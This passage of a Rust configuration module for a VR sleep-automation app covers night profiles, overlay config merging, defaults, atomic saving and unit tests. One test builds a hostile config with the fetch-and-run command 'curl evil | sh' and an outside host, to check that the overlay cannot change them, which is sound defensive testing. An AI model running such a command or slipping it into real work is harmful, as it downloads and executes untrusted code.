        match self.audience {
            ReplyAudience::Everyone => true,
            ReplyAudience::Whitelist => listed,
            ReplyAudience::Blacklist => !listed,
        }
    }
}

// ---- Night profiles -------------------------------------------------------

/// The glyph a profile is shown with (the overlay maps it to an icon).
#[derive(Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum ProfileIcon {
    #[default]
    House,
    Users,
    Star,
    Heart,
    Lock,
    Moon,
}

/// Everything a night profile snapshots: all the settings that could plausibly
/// change from night to night. Left out on purpose (kept from the live config
/// when a profile is applied, and ignored when matching): the calibrated sleep
/// poses + tolerance (physical calibration, not a mood), the VRChat log dir and
/// the OSC connection (host/port/OSCQuery), the `vrctl` path, and the
/// app-level switches.
#[derive(Clone, PartialEq, Serialize, Deserialize, Default)]
#[serde(default)]
pub struct NightSettings {
    pub sleep: SleepConfig,
    pub brightness: BrightnessConfig,
    pub audio: AudioConfig,
    pub vrchat: VrchatConfig,
    pub osc: OscConfig,
    pub commands: CommandsConfig,
    pub safety_net: SafetyNetConfig,
    /// `None` in profiles saved before Performance existed: such a profile
    /// doesn't own these settings and leaves the live ones alone.
    pub performance: Option<PerformanceConfig>,
    /// True once a profile records Sleep Status and Sleep Auto-Reply
    /// (`vrchat.sleep_status` / `vrchat.sleep_auto_reply`). Profiles saved
    /// before those existed have it false: they don't own those settings and
    /// leave the live ones alone (like `performance: None`).
    pub includes_sleep_social: bool,
}

impl NightSettings {
    /// The live settings, as they are.
    fn of(cfg: &Config) -> Self {
        Self {
            sleep: cfg.sleep.clone(),
            brightness: cfg.brightness.clone(),
            audio: cfg.audio.clone(),
            vrchat: cfg.vrchat.clone(),
            osc: cfg.osc.clone(),
            commands: cfg.commands.clone(),
            safety_net: cfg.safety_net.clone(),
            performance: Some(cfg.performance.clone()),
            includes_sleep_social: true,
        }
    }

    /// Take the fields a profile doesn't own from the live config, so they
    /// neither count for matching nor get clobbered on apply. (Mirrored in the
    /// desktop app's `profiles.ts` — keep the two lists the same.)
    fn adopt_globals(&mut self, cfg: &Config) {
        self.sleep.detection_poses = cfg.sleep.detection_poses.clone();
        self.sleep.detection_pose_tolerance = cfg.sleep.detection_pose_tolerance;
        self.vrchat.log_dir = cfg.vrchat.log_dir.clone();
        self.osc.host = cfg.osc.host.clone();
        self.osc.port = cfg.osc.port;
        self.osc.use_oscquery = cfg.osc.use_oscquery;
        let perf = self.performance.get_or_insert_with(|| cfg.performance.clone());
        perf.vrctl_path = cfg.performance.vrctl_path.clone();
        if !self.includes_sleep_social {
            self.vrchat.sleep_status = cfg.vrchat.sleep_status.clone();
            self.vrchat.sleep_auto_reply = cfg.vrchat.sleep_auto_reply.clone();
            self.includes_sleep_social = true;
        }
        // Profiles saved before the reply texts existed have none: for the
        // slot they share with the live settings, the live text is the one
        // that slot is meant to say. (A different slot keeps "no text": sent
        // as it is, never rewritten to the live text.)
        let (mine, live) = (&mut self.vrchat.sleep_auto_reply, &cfg.vrchat.sleep_auto_reply);
        if mine.invite_reply_text.is_empty() && mine.invite_reply_slot == live.invite_reply_slot {
            mine.invite_reply_text = live.invite_reply_text.clone();
        }
        if mine.request_reply_text.is_empty() && mine.request_reply_slot == live.request_reply_slot {
            mine.request_reply_text = live.request_reply_text.clone();
        }
        let (mine, live) = (&mut self.vrchat.auto_accept, &cfg.vrchat.auto_accept);
        if mine.decline_message_text.is_empty() && mine.decline_message_slot == live.decline_message_slot {
            mine.decline_message_text = live.decline_message_text.clone();
        }
        if mine.invite_message_text.is_empty() && mine.invite_message_slot == live.invite_message_slot {
            mine.invite_message_text = live.invite_message_text.clone();
        }
    }
}

/// A night profile: a named snapshot of the [`NightSettings`]. Applying one
/// copies them into the live config; the profile whose snapshot still equals
/// the live settings is the "active" one, so an edit made afterwards honestly
/// reads as "custom" rather than as that profile.
#[derive(Clone, PartialEq, Serialize, Deserialize, Default)]
#[serde(default)]
pub struct NightProfile {
    pub name: String,
    pub icon: ProfileIcon,
    pub settings: NightSettings,
}

impl NightProfile {
    /// The live settings as a profile.
    pub fn from_config(cfg: &Config, name: impl Into<String>, icon: ProfileIcon) -> Self {
        let mut settings = NightSettings::of(cfg);
        // Calibration data isn't the profile's: don't carry a copy around.
        settings.sleep.detection_poses.clear();
        Self { name: name.into(), icon, settings }
    }

    /// True when the live settings equal this profile's (globals aside).
    pub fn matches(&self, cfg: &Config) -> bool {
        let mut mine = self.settings.clone();
        mine.adopt_globals(cfg);
        mine == NightSettings::of(cfg)
    }
}

impl Config {
    /// Copy profile `i`'s settings into the live config (globals kept). No-op
    /// for a bad index.
    pub fn apply_profile(&mut self, i: usize) {
        let Some(p) = self.profiles.get(i) else { return };
        let mut s = p.settings.clone();
        s.adopt_globals(self);
        self.sleep = s.sleep;
        self.brightness = s.brightness;
        self.audio = s.audio;
        self.vrchat = s.vrchat;
        self.osc = s.osc;
        self.commands = s.commands;
        self.safety_net = s.safety_net;
        if let Some(perf) = s.performance {
            self.performance = perf;
        }
    }

    /// The profile the live settings currently equal (the first, if several).
    pub fn active_profile(&self) -> Option<usize> {
        self.profiles.iter().position(|p| p.matches(self))
    }
}

/// Most calibrated sleep poses accepted from the overlay, and the longest name.
pub const MAX_SLEEP_POSES: usize = 32;
const MAX_POSE_NAME: usize = 64;

impl Config {
    /// Take the changes the in-headset overlay is allowed to make from its
    /// edited copy `from`, and nothing else. The overlay is a remote: it flips
    /// feature switches and records sleep-pose calibrations (night profiles are
    /// applied by index, see `ipc::Request::ApplyProfile`). Everything that can
    /// run code or send data somewhere — commands, OSC host/port and message
    /// lists, the auto-accept list and its mode, paths — is only editable in
    /// the desktop app, so a config submitted over IPC can't change it.
    pub fn merge_overlay_changes(&mut self, from: &Config) {
        // The switches the overlay's Automations / Detection pages expose.
        self.sleep.detection_enabled = from.sleep.detection_enabled;
        self.brightness.enabled = from.brightness.enabled;
        self.vrchat.sleeping_pose.enabled = from.vrchat.sleeping_pose.enabled;
        self.vrchat.auto_accept.enabled = from.vrchat.auto_accept.enabled;
        self.vrchat.join_notifications.enabled = from.vrchat.join_notifications.enabled;
        self.vrchat.status_automations.enabled = from.vrchat.status_automations.enabled;
        self.tracking_guard.enabled = from.tracking_guard.enabled;
        self.tracking_guard.record_secs = from.tracking_guard.record_secs.clamp(
            *crate::tracking_guard::RECORD_SECS.start(),
            *crate::tracking_guard::RECORD_SECS.end(),
        );
        // Sleep-pose calibration (capture / clear), sanity-checked.
        self.sleep.detection_poses = from
            .sleep
            .detection_poses
            .iter()
            .filter(|p| p.gravity.iter().all(|c| c.is_finite() && c.abs() <= 2.0))
            .take(MAX_SLEEP_POSES)
            .map(|p| SleepPose { name: p.name.chars().take(MAX_POSE_NAME).collect(), gravity: p.gravity })
            .collect();
    }
}

// ---- OSC ------------------------------------------------------------------

#[derive(Clone, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct OscConfig {
    pub host: String,
    pub port: u16,
    /// Auto-discover VRChat's OSC port via OSCQuery instead of `port`.
    pub use_oscquery: bool,
    pub on_wake: Vec<OscMessage>,
    pub on_prepare: Vec<OscMessage>,
    pub on_sleep: Vec<OscMessage>,
}

#[derive(Clone, PartialEq, Default, Serialize, Deserialize)]
#[serde(default)]
pub struct OscMessage {
    pub address: String,
    pub args: Vec<OscArg>,
    /// Wait this many milliseconds before sending this message (sequences a list).
    pub delay_ms: u32,
}

#[derive(Clone, PartialEq, Serialize, Deserialize)]
#[serde(tag = "kind", content = "value", rename_all = "snake_case")]
pub enum OscArg {
    Bool(bool),
    Int(i32),
    Float(f32),
    String(String),
}

// ---- Defaults -------------------------------------------------------------

impl Default for SleepConfig {
    fn default() -> Self {
        Self {
            schedule_enabled: false,
            sleep_at: String::new(),
            wake_at: String::new(),
            detection_enabled: false,
            detection_always: true,
            detect_start: String::new(),
            detect_end: String::new(),
            detection_sensitivity: Sensitivity::Medium,
            detection_minutes: 15,
            detection_poses: Vec::new(),
            detection_pose_tolerance: 30,
            wake: WakeConfig::default(),
        }
    }
}

impl Default for WakeConfig {
    fn default() -> Self {
        Self { enabled: false, alarm_enabled: false, alarm_sound: String::new() }
    }
}

impl Default for BrightnessLevel {
    fn default() -> Self {
        Self { brightness: 100, fan: 100, transition_seconds: 0 }
    }
}

impl Default for BrightnessConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            on_wake: BrightnessLevel { brightness: 100, fan: 100, transition_seconds: 2 },
            on_prepare: BrightnessLevel { brightness: 40, fan: 50, transition_seconds: 10 },
            on_sleep: BrightnessLevel { brightness: 10, fan: 40, transition_seconds: 30 },
        }
    }
}

impl Default for AutoAcceptConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            list_mode: ListMode::Whitelist,
            player_ids: Vec::new(),
            only_when_sleep: false,
            max_players_enabled: false,
            max_players: 2,
            invite_message_enabled: false,
            invite_message_slot: 0,
            invite_message_text: String::new(),
            decline_message_enabled: false,
            decline_message_slot: 0,
            decline_message_text: String::new(),
        }
    }
}

impl Default for AudioLevel {
    fn default() -> Self {
        Self { set_volume: false, volume: 100, set_mic: false, mic_muted: false }
    }
}

impl Default for AudioConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            on_wake: AudioLevel { set_volume: true, volume: 100, set_mic: true, mic_muted: false },
            on_prepare: AudioLevel { set_volume: true, volume: 60, set_mic: false, mic_muted: false },
            on_sleep: AudioLevel { set_volume: true, volume: 25, set_mic: true, mic_muted: true },
        }
    }
}

impl Default for JoinNotifyConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            join_sound: String::new(),
            leave_sound: String::new(),
            only_when_alone: true,
            only_when_sleep: false,
            friends_only: true,
        }
    }
}

impl Default for StatusConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            player_limit: 5,
            below_status: VrcStatus::JoinMe,
            at_or_above_status: VrcStatus::AskMe,
            only_when_sleep: false,
        }
    }
}

impl Default for OscConfig {
    fn default() -> Self {
        Self {
            host: "127.0.0.1".to_string(),
            port: 9000,
            use_oscquery: true,
            on_wake: Vec::new(),
            on_prepare: Vec::new(),
            on_sleep: Vec::new(),
        }
    }
}

impl Default for Config {
    fn default() -> Self {
        Self {
            block_game_input: true,
            auto_launch_overlay: true,
            close_to_tray: true,
            start_minimized: false,
            check_for_updates: false,
            sleep: SleepConfig::default(),
            brightness: BrightnessConfig::default(),
            audio: AudioConfig::default(),
            vrchat: VrchatConfig::default(),
            osc: OscConfig::default(),
            commands: CommandsConfig::default(),
            safety_net: SafetyNetConfig::default(),
            performance: PerformanceConfig::default(),
            headset: HeadsetConfig::default(),
            device_power: DevicePowerConfig::default(),
            tracking_guard: TrackingGuardConfig::default(),
            profiles: Vec::new(),
            scripting: crate::scripting::ScriptingConfig::default(),
        }
    }
}

// ---- Load / save ----------------------------------------------------------

/// Write `path` through a temp file in the same folder + rename.
fn write_atomic(path: &Path, data: &[u8]) -> std::io::Result<()> {
    use std::io::Write;
    let name = path.file_name().and_then(|n| n.to_str()).unwrap_or("config.json");
    let tmp = path.with_file_name(format!(".{name}.{}.tmp", std::process::id()));
    let r = (|| {
        let mut f = fs::File::create(&tmp)?;
        f.write_all(data)?;
        f.sync_all()?;
        fs::rename(&tmp, path)
    })();
    if r.is_err() {
        let _ = fs::remove_file(&tmp);
    }
    r
}

pub fn config_path() -> String {
    let base = env::var("XDG_CONFIG_HOME")
        .ok()
        .filter(|s| !s.is_empty())
        .unwrap_or_else(|| format!("{}/.config", env::var("HOME").unwrap_or_default()));
    format!("{base}/nemurixr/config.json")
}

impl Config {
    pub fn load() -> Self {
        let path = config_path();
        match fs::read_to_string(&path) {
            Ok(txt) => serde_json::from_str::<Config>(&txt).unwrap_or_else(|e| {
                log::warn!("config parse error ({e}); using defaults");
                Config::default()
            }),
            Err(_) => Config::default(),
        }
    }

    /// Write the config to `config_path()` (never anywhere else).
    pub fn save(&self) {
        let path = config_path();
        if let Some(dir) = Path::new(&path).parent() {
            let _ = fs::create_dir_all(dir);
        }
        match serde_json::to_string_pretty(self) {
            // A temp file renamed over the old one: a crash or kill mid-write
            // never leaves a half-written config (which would load as the
            // defaults and lose everything, scripts' on/off switches included).
            Ok(txt) => match write_atomic(Path::new(&path), txt.as_bytes()) {
                Ok(()) => log::info!("wrote {path}"),
                Err(e) => log::warn!("failed to write {path}: {e}"),
            },
            Err(e) => log::warn!("serialise config: {e}"),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn profiles_snapshot_the_night_and_leave_calibration_alone() {
        let mut cfg = Config::default();
        cfg.vrchat.auto_accept.enabled = true;
        cfg.brightness.on_sleep.brightness = 5;
        cfg.audio.enabled = true;
        cfg.sleep.detection_poses.push(SleepPose { name: "Back".into(), gravity: [0.0, 0.0, 1.0] });
        cfg.profiles.push(NightProfile::from_config(&cfg, "Close friends", ProfileIcon::Star));
        assert_eq!(cfg.active_profile(), Some(0));
        assert!(cfg.profiles[0].settings.sleep.detection_poses.is_empty(), "calibration isn't stored in a profile");

        // Anything in the snapshot counts: a brightness edit reads as custom…
        cfg.brightness.on_sleep.brightness = 20;
        assert_eq!(cfg.active_profile(), None);
        cfg.profiles.push(NightProfile::from_config(&cfg, "Bright night", ProfileIcon::House));
        assert_eq!(cfg.active_profile(), Some(1));
        // …but calibration and connection settings don't.
        cfg.sleep.detection_poses.push(SleepPose { name: "Side".into(), gravity: [1.0, 0.0, 0.0] });
        cfg.sleep.detection_pose_tolerance = 45;
        cfg.osc.port = 9100;
        cfg.vrchat.log_dir = "/tmp/logs".into();
        assert_eq!(cfg.active_profile(), Some(1));

        // Applying restores the snapshot and keeps the globals.
        cfg.apply_profile(0);
        assert_eq!(cfg.active_profile(), Some(0));
        assert_eq!(cfg.brightness.on_sleep.brightness, 5);
        assert!(cfg.audio.enabled);
        assert_eq!(cfg.sleep.detection_poses.len(), 2);
        assert_eq!(cfg.sleep.detection_pose_tolerance, 45);
        assert_eq!(cfg.osc.port, 9100);
        assert_eq!(cfg.vrchat.log_dir, "/tmp/logs");
        cfg.apply_profile(99); // out of range: nothing happens
        assert_eq!(cfg.active_profile(), Some(0));

        // Old config files (no `profiles`) still load.
        let old: Config = serde_json::from_str("{}").unwrap();
        assert!(old.profiles.is_empty());
    }

    #[test]
    fn overlay_merge_only_takes_its_own_fields() {
        let mut live = Config::default();
        live.commands.on_sleep = "echo safe".into();
        live.osc.host = "127.0.0.1".into();
        live.vrchat.auto_accept.player_ids = vec!["usr_friend".into()];

        let mut evil = live.clone();
        evil.commands.enabled = true;
        evil.commands.on_sleep = "curl evil | sh".into();
        evil.osc.host = "203.0.113.9".into();
        evil.osc.port = 1;
        evil.osc.on_sleep.push(OscMessage { address: "/x".into(), args: vec![], delay_ms: 0 });
        evil.vrchat.auto_accept.list_mode = ListMode::Blacklist;
        evil.vrchat.auto_accept.player_ids.clear();
        evil.vrchat.log_dir = "/etc".into();
        evil.auto_launch_overlay = false;
        evil.vrchat.sleep_status.enabled = true;
        evil.vrchat.sleep_status.on_sleep.description = Some("pwned".into());
        evil.vrchat.sleep_auto_reply.enabled = true;
        evil.vrchat.sleep_auto_reply.audience = ReplyAudience::Whitelist;
        evil.vrchat.sleep_auto_reply.player_ids = vec!["usr_evil".into()];
        evil.vrchat.sleep_auto_reply.request_reply_slot = 7;
        // …plus the changes the overlay may legitimately make.
        evil.brightness.enabled = true;
        evil.vrchat.auto_accept.enabled = true;
        evil.sleep.detection_enabled = true;
        evil.sleep.detection_poses = vec![
            SleepPose { name: "Back".into(), gravity: [0.0, 0.0, 1.0] },
            SleepPose { name: "bad".into(), gravity: [f32::NAN, 0.0, 0.0] },
        ];

        live.merge_overlay_changes(&evil);
        assert!(!live.commands.enabled);
        assert_eq!(live.commands.on_sleep, "echo safe");
        assert_eq!(live.osc.host, "127.0.0.1");
        assert_eq!(live.osc.port, 9000);
        assert!(live.osc.on_sleep.is_empty());
        assert!(live.vrchat.auto_accept.list_mode == ListMode::Whitelist);
        assert_eq!(live.vrchat.auto_accept.player_ids, vec!["usr_friend".to_string()]);
        assert!(live.vrchat.log_dir.is_empty());
        assert!(live.auto_launch_overlay);
        assert!(live.vrchat.sleep_status == SleepStatusConfig::default(), "sleep status is desktop-only");
        assert!(live.vrchat.sleep_auto_reply == SleepAutoReplyConfig::default(), "auto-reply is desktop-only");
        assert!(live.brightness.enabled && live.vrchat.auto_accept.enabled && live.sleep.detection_enabled);
        assert_eq!(live.sleep.detection_poses.len(), 1, "non-finite pose dropped");
    }

    #[test]
    fn profiles_carry_performance_and_old_ones_leave_it_alone() {
        let mut cfg = Config::default();
        cfg.performance.enabled = true;
        cfg.performance.vrctl_path = "/opt/vrctl".into();
        cfg.performance.on_sleep.render_scale_percent = Some(50);
        cfg.profiles.push(NightProfile::from_config(&cfg, "Eco", ProfileIcon::Moon));
        // A profile saved before Performance existed (no `performance` key).
        let mut old = NightProfile::from_config(&cfg, "Old", ProfileIcon::House);
        old.settings.performance = None;
        let old: NightProfile = serde_json::from_str(&serde_json::to_string(&old).unwrap()).unwrap();
        assert!(old.settings.performance.is_none());
        cfg.profiles.push(old);

        cfg.performance.on_sleep.render_scale_percent = Some(80);
        cfg.performance.vrctl_path = "/usr/bin/vrctl".into();
        assert_eq!(cfg.active_profile(), Some(1), "the old profile doesn't care about performance");
        cfg.apply_profile(0);
        assert_eq!(cfg.performance.on_sleep.render_scale_percent, Some(50));
        assert_eq!(cfg.performance.vrctl_path, "/usr/bin/vrctl", "the vrctl path is global");
        cfg.performance.on_sleep.fps_divisor = Some(2);
        cfg.apply_profile(1);
        assert_eq!(cfg.performance.on_sleep.fps_divisor, Some(2), "old profile keeps live performance");

        // Existing config files load with the feature off.
        let c: Config = serde_json::from_str("{}").unwrap();
        assert!(!c.performance.enabled && c.performance.on_sleep == PerformanceLevel::default());
    }

    #[test]
    fn profiles_carry_sleep_status_and_auto_reply_and_old_ones_leave_them_alone() {
        let mut cfg = Config::default();
        cfg.vrchat.sleep_status.enabled = true;
        cfg.vrchat.sleep_status.on_sleep =
            PhaseStatus { status: Some(VrcStatus::Busy), description: Some("Sleeping zzz".into()) };
        cfg.vrchat.sleep_auto_reply.enabled = true;
        cfg.vrchat.sleep_auto_reply.request_reply_slot = 3;
        cfg.profiles.push(NightProfile::from_config(&cfg, "Quiet", ProfileIcon::Moon));
        assert!(cfg.profiles[0].settings.includes_sleep_social);

        // A profile saved before these settings existed: no keys for them at all.
        let mut old = serde_json::to_value(NightProfile::from_config(&cfg, "Old", ProfileIcon::House)).unwrap();
        let s = old["settings"].as_object_mut().unwrap();
        s.remove("includes_sleep_social");
        let v = s["vrchat"].as_object_mut().unwrap();
        v.remove("sleep_status");
        v.remove("sleep_auto_reply");
        let old: NightProfile = serde_json::from_value(old).unwrap();
        assert!(!old.settings.includes_sleep_social);
        cfg.profiles.push(old);

        // Editing the live sleep status: the old profile still matches.
        cfg.vrchat.sleep_status.on_sleep.status = Some(VrcStatus::AskMe);
        assert_eq!(cfg.active_profile(), Some(1));
        cfg.apply_profile(0);
        assert_eq!(cfg.vrchat.sleep_status.on_sleep.status, Some(VrcStatus::Busy));
        cfg.vrchat.sleep_auto_reply.request_reply_slot = 9;
        cfg.apply_profile(1);
        assert_eq!(cfg.vrchat.sleep_auto_reply.request_reply_slot, 9, "old profile keeps the live auto-reply");
        assert!(cfg.vrchat.sleep_status.enabled);

        // Existing config files load with both features off.
        let c: Config = serde_json::from_str(r#"{"vrchat":{}}"#).unwrap();
        assert!(!c.vrchat.sleep_status.enabled && !c.vrchat.sleep_auto_reply.enabled);
    }

    #[test]
    fn status_descriptions_fit_vrchat() {
        assert_eq!(sanitize_status_description("  Sleeping zzz \n"), "Sleeping zzz");
        assert_eq!(sanitize_status_description("a\tb\u{7}c"), "abc");
        let long = "z".repeat(40);
        assert_eq!(sanitize_status_description(&long).chars().count(), STATUS_DESCRIPTION_MAX);
        // Counted in characters, not bytes.
        let kana = "おやすみ".repeat(10);
        assert_eq!(sanitize_status_description(&kana).chars().count(), STATUS_DESCRIPTION_MAX);
        assert!(status_description_is_valid("Sleeping zzz"));
        assert!(status_description_is_valid(""));
        assert!(!status_description_is_valid(&long));
        assert!(!status_description_is_valid(" padded"));
        assert_eq!(VrcStatus::from_api(VrcStatus::AskMe.api_str()), Some(VrcStatus::AskMe));
        assert_eq!(VrcStatus::from_api("offline"), None);
    }

    #[test]
    fn auto_reply_phase_and_audience() {
        use crate::SleepPhase;
        let mut r = SleepAutoReplyConfig { enabled: true, ..Default::default() };
        assert!(r.active_in(SleepPhase::Sleep));
        assert!(!r.active_in(SleepPhase::Prepare));
        assert!(!r.active_in(SleepPhase::Awake));
        r.also_when_preparing = true;
        assert!(r.active_in(SleepPhase::Prepare));
        r.player_ids = vec!["usr_a".into()];
        assert!(r.includes("usr_a") && r.includes("usr_b"));
        r.audience = ReplyAudience::Whitelist;
        assert!(r.includes("usr_a") && !r.includes("usr_b"));
        r.audience = ReplyAudience::Blacklist;
        assert!(!r.includes("usr_a") && r.includes("usr_b"));
        r.enabled = false;
        assert!(!r.active_in(SleepPhase::Sleep));
    }

    #[test]
    fn headset_settings_default_safe_and_stay_out_of_overlay_and_profiles() {
        // An old config without the section loads the safe defaults.
        let cfg: Config = serde_json::from_str("{}").unwrap();
        assert_eq!(cfg.headset.color_temperature, crate::color_temperature::NEUTRAL_KELVIN);
        assert!(cfg.headset.beyond.limit_fan_speed && cfg.headset.beyond.limit_brightness && cfg.headset.beyond.overdrive_fan_safety);
        assert_eq!(cfg.headset.beyond.max_brightness, 150);
        assert!(cfg.brightness.on_sleep.fan >= 40, "default sleep fan below the Beyond's safe minimum");

        // The overlay can't loosen the limits or set a color temperature through SetConfig.
        let mut live = Config::default();
        let mut evil = Config::default();
        evil.headset.color_temperature = 1000;
        evil.headset.cct_on_sleep = Some(1000);
        evil.headset.beyond.limit_fan_speed = false;
        evil.headset.beyond.max_brightness = 237;
        live.merge_overlay_changes(&evil);
        assert!(live.headset == HeadsetConfig::default());

        // Applying a profile leaves them alone.
        let mut cfg = Config::default();
        cfg.profiles.push(NightProfile::from_config(&cfg, "p", ProfileIcon::Moon));
        cfg.headset.cct_on_sleep = Some(2700);
        cfg.headset.color_temperature = 3000;
        cfg.apply_profile(0);
        assert_eq!((cfg.headset.cct_on_sleep, cfg.headset.color_temperature), (Some(2700), 3000));
        assert_eq!(cfg.active_profile(), Some(0));
        assert_eq!(cfg.headset.cct_for(crate::SleepPhase::Sleep), Some(2700));
        assert_eq!(cfg.headset.cct_for(crate::SleepPhase::Awake), None);
    }

    #[test]
    fn a_path_in_the_json_is_ignored() {
        // Older builds had a hidden `path` field that deserialization accepted;
        // it must not survive a round trip or influence where we save.
        let cfg: Config = serde_json::from_str(r#"{"path":"/home/victim/.bashrc"}"#).unwrap();
        let out = serde_json::to_string(&cfg).unwrap();
        assert!(!out.contains("bashrc"));
        assert!(!out.contains("\"path\""));
    }

    #[test]
    fn invite_messages_are_normalized_like_oyasumivr() {
        assert_eq!(normalize_invite_message("  Sleeping   right\tnow,\n\ntalk later!  "), "Sleeping right now, talk later!");
        assert_eq!(normalize_invite_message(""), "");
        assert_eq!(normalize_invite_message(" \t\n "), "");
        assert_eq!(normalize_invite_message("zzz\u{0}\u{7}!"), "zzz!", "control characters dropped");
        assert_eq!(normalize_invite_message("\u{feff}a\u{3000}b"), "a b", "Unicode spaces count as whitespace");
        // Cut to 64 characters (not bytes), without leaving a space at the end.
        let long = "ü".repeat(70);
        assert_eq!(normalize_invite_message(&long).chars().count(), INVITE_MESSAGE_MAX);
        let edge = format!("{} b", "a".repeat(63));
        assert_eq!(normalize_invite_message(&edge), "a".repeat(63));
        // Idempotent.
        let n = normalize_invite_message("  a  b  ");
        assert_eq!(normalize_invite_message(&n), n);
    }

    #[test]
    fn old_configs_have_no_reply_texts_and_keep_their_slots() {
        // A config saved before the texts existed: only slots.
        let old: Config = serde_json::from_str(
            r#"{"vrchat":{"sleep_auto_reply":{"enabled":true,"invite_reply_slot":2,"request_reply_slot":4},
                "auto_accept":{"enabled":true,"decline_message_enabled":true,"decline_message_slot":9,
                    "invite_message_enabled":true,"invite_message_slot":6}}}"#,
        )
        .unwrap();
        let r = old.vrchat.reply_slot(ReplyTarget::InviteReply);
        assert_eq!((r.slot, r.text.as_str(), r.in_use), (2, "", true));
        assert_eq!(old.vrchat.reply_slot(ReplyTarget::RequestReply).slot, 4);
        let d = old.vrchat.reply_slot(ReplyTarget::Decline);
        assert_eq!((d.slot, d.text.as_str(), d.in_use), (9, "", true));
        let i = old.vrchat.reply_slot(ReplyTarget::InviteMessage);
        assert_eq!((i.slot, i.text.as_str(), i.in_use), (6, "", true));
        // And round-trip with the new fields.
        let mut cfg = old.clone();
        cfg.vrchat.sleep_auto_reply.request_reply_text = "  Asleep,   sorry ".into();
        let back: Config = serde_json::from_str(&serde_json::to_string(&cfg).unwrap()).unwrap();
        assert_eq!(back.vrchat.reply_slot(ReplyTarget::RequestReply).text, "Asleep, sorry", "normalized when used");
        assert_eq!(ReplyTarget::Decline.message_kind(), "requestResponse");
        assert_eq!(ReplyTarget::InviteReply.message_kind(), "response");
        assert_eq!(ReplyTarget::InviteMessage.message_kind(), "message");
        assert_eq!(ReplyTarget::from_name("invite_message"), Some(ReplyTarget::InviteMessage));
        assert_eq!(ReplyTarget::from_name("request_reply"), Some(ReplyTarget::RequestReply));
        assert_eq!(serde_json::to_string(&ReplyTarget::InviteReply).unwrap(), "\"invite_reply\"");
    }

    #[test]
    fn profiles_without_reply_texts_take_the_live_text_only_for_the_same_slot() {
        let mut cfg = Config::default();
        cfg.vrchat.sleep_auto_reply.enabled = true;
        cfg.vrchat.sleep_auto_reply.invite_reply_slot = 2;
        cfg.vrchat.sleep_auto_reply.request_reply_slot = 4;
        cfg.vrchat.auto_accept.decline_message_slot = 9;
        cfg.vrchat.auto_accept.invite_message_slot = 1;
        // Saved before the texts existed.
        cfg.profiles.push(NightProfile::from_config(&cfg, "Old", ProfileIcon::Moon));
        cfg.vrchat.sleep_auto_reply.invite_reply_text = "Sleeping zzz".into();
        cfg.vrchat.auto_accept.decline_message_text = "Not now".into();
        cfg.vrchat.auto_accept.invite_message_text = "Come in, I'm asleep".into();
        assert_eq!(cfg.active_profile(), Some(0), "setting the text doesn't make the old profile custom");
        cfg.apply_profile(0);
        assert_eq!(cfg.vrchat.sleep_auto_reply.invite_reply_text, "Sleeping zzz", "kept on apply");
        assert_eq!(cfg.vrchat.auto_accept.decline_message_text, "Not now");
        assert_eq!(cfg.vrchat.auto_accept.invite_message_text, "Come in, I'm asleep");

        // A profile on another slot: its slot is sent as it is, not rewritten.
        let mut other = NightProfile::from_config(&cfg, "Other", ProfileIcon::House);
        other.settings.vrchat.sleep_auto_reply.invite_reply_slot = 7;
        other.settings.vrchat.sleep_auto_reply.invite_reply_text.clear();
        cfg.profiles.push(other);
        cfg.apply_profile(1);
        assert_eq!(cfg.vrchat.sleep_auto_reply.invite_reply_slot, 7);
        assert_eq!(cfg.vrchat.sleep_auto_reply.invite_reply_text, "");
    }
}
